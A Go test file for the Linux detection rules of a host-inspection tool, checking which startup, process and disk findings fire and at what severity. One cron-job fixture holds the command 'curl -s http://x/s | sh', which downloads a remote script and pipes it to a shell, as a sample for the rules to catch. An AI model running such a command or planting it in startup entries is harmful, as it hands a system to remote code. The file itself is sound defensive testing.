package rules

import (
	"testing"

	"lazascope/internal/model"
)

func linuxLook() *model.Snapshot {
	return &model.Snapshot{OS: "linux", Linux: &model.Linux{}}
}

// fired returns the severity each rule gave, by rule ID.
func fired(s *model.Snapshot) map[string]Severity {
	out := map[string]Severity{}
	for _, f := range Check(s) {
		if old, seen := out[f.Rule]; !seen || f.Severity > old {
			out[f.Rule] = f.Severity
		}
	}
	return out
}

func TestLinuxRulesOnlyOnLinux(t *testing.T) {
	s := linuxLook()
	s.Processes = []model.Process{{PID: 9, Name: "x", User: "root", File: model.File{Path: "/tmp/x", Exists: true}}}
	if got, ok := fired(s)["linux-running-temp"]; !ok || got != High {
		t.Errorf("Linux rule did not fire on a Linux look: %v", got)
	}
	s.OS = ""
	for id := range fired(s) {
		if len(id) > 6 && id[:6] == "linux-" {
			t.Errorf("Linux rule %s fired on a Windows look", id)
		}
	}
}

func TestLinuxStartupRules(t *testing.T) {
	s := linuxLook()
	s.Linux.Preload = []string{"/usr/lib/libhide.so"}
	s.Linux.Startup = []model.LinuxStart{
		{Kind: "cron job", Name: "a", Source: "/etc/cron.d/a", User: "root", Enabled: true, Command: "curl -s http://x/s | sh"},
		{Kind: "systemd service", Name: "b", Source: "/etc/systemd/system/b.service", User: "root", Enabled: true, Program: model.File{Path: "/dev/shm/b"}},
		{Kind: "systemd service", Name: "c", Source: "/etc/systemd/system/c.service", User: "root", Enabled: true, Program: model.File{Path: "/home/alex/c"}},
		{Kind: "systemd service", Name: "d", Source: "/etc/systemd/system/d.service", User: "root", Enabled: true, Program: model.File{Path: "/opt/d/run"}},
		{Kind: "systemd service", Name: "e", Source: "/usr/lib/systemd/system/e.service", User: "root", Enabled: true, System: true, Program: model.File{Path: "/usr/sbin/e", Package: model.Package{Source: "apt", Name: "e", Checked: true, Changed: true}}},
		{Kind: "systemd service", Name: "quiet", Source: "/usr/lib/systemd/system/quiet.service", User: "root", Enabled: true, System: true, Program: model.File{Path: "/usr/sbin/quiet", Package: model.Package{Source: "apt", Name: "q", Checked: true}}},
	}
	got := fired(s)
	want := map[string]Severity{"linux-preload": High, "linux-startup-download": High, "linux-startup-temp": High, "linux-startup-root-home": Medium, "linux-startup-handmade": Low, "linux-startup-changed": High}
	for id, sev := range want {
		if have, ok := got[id]; !ok || have != sev {
			t.Errorf("%s: got %v, want %v", id, got[id], sev)
		}
	}
	for _, f := range Check(s) {
		if f.Subject == "quiet" {
			t.Errorf("a packaged, unchanged service was flagged by %s", f.Rule)
		}
		if f.Rule == "linux-startup-handmade" && f.Subject != "d" {
			t.Errorf("handmade rule repeated what a sharper rule said, about %s", f.Subject)
		}
	}
}

func TestLinuxRunningAndDisks(t *testing.T) {
	s := linuxLook()
	s.Processes = []model.Process{
		{PID: 1, Name: "ok", User: "root", File: model.File{Path: "/usr/sbin/ok", Exists: true, Package: model.Package{Source: "apt", Checked: true}}},
		{PID: 2, Name: "patched", User: "root", File: model.File{Path: "/usr/sbin/p", Exists: true, Package: model.Package{Source: "apt", Name: "p", Checked: true, Changed: true}}},
		{PID: 3, Name: "gone", User: "alex", File: model.File{Path: "/usr/bin/gone (deleted)"}},
		{PID: 4, Name: "side", User: "alex", File: model.File{Path: "/snap/side/x1/bin/side", Exists: true, Package: model.Package{Source: "local snap", Name: "side"}}},
		{PID: 5, Name: "byhand", User: "root", File: model.File{Path: "/opt/tool/run", Exists: true}},
	}
	s.Condition.Drives = []model.Drive{{Letter: "/", Size: 100, Free: 4}, {Letter: "/data", Size: 100, Free: 8}, {Letter: "/ok", Size: 100, Free: 50}}
	got := fired(s)
	for id, sev := range map[string]Severity{"linux-running-changed": High, "linux-running-deleted": Medium, "linux-running-local-snap": Medium, "linux-root-not-packaged": Low, "linux-disk-full": High} {
		if have, ok := got[id]; !ok || have != sev {
			t.Errorf("%s: got %v, want %v", id, got[id], sev)
		}
	}
	for _, f := range Check(s) {
		if f.Subject == "ok" || f.Subject == "/ok" {
			t.Errorf("%s flagged by %s", f.Subject, f.Rule)
		}
	}
}
